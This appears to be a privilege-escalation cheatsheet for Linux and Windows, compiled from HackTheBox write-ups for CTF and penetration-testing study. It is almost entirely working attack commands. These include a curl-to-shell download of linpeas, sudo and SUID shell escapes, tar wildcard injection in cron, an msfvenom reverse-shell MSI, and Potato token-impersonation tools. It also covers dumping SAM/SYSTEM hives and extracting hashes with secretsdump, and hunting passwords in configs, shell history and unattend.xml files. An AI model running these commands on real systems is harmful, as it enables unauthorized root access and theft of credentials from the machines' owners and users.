# Privilege Escalation Cheatsheet
> Linux & Windows techniques from HTB/0xdf writeups

---

## Linux Privilege Escalation

### Automated Enumeration
```bash
# LinPEAS (best first step)
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh

# LinEnum
./LinEnum.sh -t

# Linux Smart Enumeration
./lse.sh -l 1
```

### Manual Checks (In Order)

```bash
# 1. Sudo permissions (MOST COMMON in CTFs)
sudo -l
# Check GTFOBins: https://gtfobins.github.io/

# 2. SUID binaries
find / -perm -4000 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
# Check GTFOBins for each

# 3. Capabilities
getcap -r / 2>/dev/null
# python3 with cap_setuid → python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'

# 4. Cron jobs
cat /etc/crontab
ls -la /etc/cron.*
crontab -l
# Writable scripts run by root?

# 5. Writable files/dirs
find / -writable -type f 2>/dev/null | grep -v proc
ls -la /etc/passwd  # Writable? Add user with root GID

# 6. Interesting files
find / -name "*.bak" -o -name "*.old" -o -name "*.conf" 2>/dev/null
find / -name "id_rsa" 2>/dev/null
cat /home/*/.bash_history
cat /var/log/auth.log

# 7. Internal services
netstat -tulnp
ss -tulnp
# Services only on localhost? Port forward!

# 8. Kernel exploits (last resort)
uname -a
# Search: searchsploit linux kernel <version>
```

### Common GTFOBins Exploits
```bash
# vim/vi with sudo
sudo vim -c '!sh'

# find with sudo
sudo find / -exec /bin/sh \;

# python with sudo
sudo python3 -c 'import os;os.system("/bin/bash")'

# tar (wildcard exploitation in cron)
echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=sh shell.sh"

# env with sudo
sudo env /bin/bash
```

---

## Windows Privilege Escalation

### Automated Enumeration
```bash
# WinPEAS
.\winPEAS.exe

# PowerUp
. .\PowerUp.ps1; Invoke-AllChecks

# SharpUp
.\SharpUp.exe
```

### Manual Checks

```powershell
# 1. Current privileges
whoami /priv
# SeImpersonatePrivilege → Potato attacks (JuicyPotato, PrintSpoofer, GodPotato)
# SeBackupPrivilege → Copy SAM/SYSTEM hives
# SeRestorePrivilege → Overwrite system files

# 2. User info
whoami /groups
net user
net localgroup administrators

# 3. Unquoted service paths
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "C:\Windows"

# 4. Weak service permissions
accesschk.exe /accepteula -uwcqv "Authenticated Users" *

# 5. Registry keys (AlwaysInstallElevated)
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# If both = 1: msfvenom -p windows/shell_reverse_tcp ... -f msi > shell.msi

# 6. Saved credentials
cmdkey /list
# If found: runas /savecred /user:admin cmd.exe

# 7. Scheduled tasks
schtasks /query /fo LIST /v | findstr /i "task\|run\|command"
```

### Potato Attacks (SeImpersonatePrivilege)
```bash
# PrintSpoofer (Windows 10 / Server 2019)
.\PrintSpoofer.exe -i -c cmd

# GodPotato (universal)
.\GodPotato.exe -cmd "cmd /c whoami"

# JuicyPotato (older Windows)
.\JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c whoami" -t *
```

### Backup Operators Group (from 0xdf Cicada/Blackfield)
```bash
# Dump SAM/SYSTEM
reg save HKLM\SAM sam.bak
reg save HKLM\SYSTEM system.bak
# Or use robocopy /b for backup privilege

# Extract hashes
secretsdump.py -sam sam.bak -system system.bak LOCAL
```

---

## Credential Hunting

```bash
# Linux
grep -r "password" /var/www/ /opt/ /home/ 2>/dev/null
find / -name "*.config" -o -name "*.conf" -o -name "*.xml" 2>/dev/null | xargs grep -l "pass" 2>/dev/null
cat /home/*/.bash_history | grep -i "pass\|ssh\|mysql"

# Windows
findstr /si "password" *.xml *.ini *.txt *.cfg
dir /s /b *pass* *cred* *vnc* *.config
type C:\unattend.xml
type C:\Windows\Panther\Unattend.xml
```
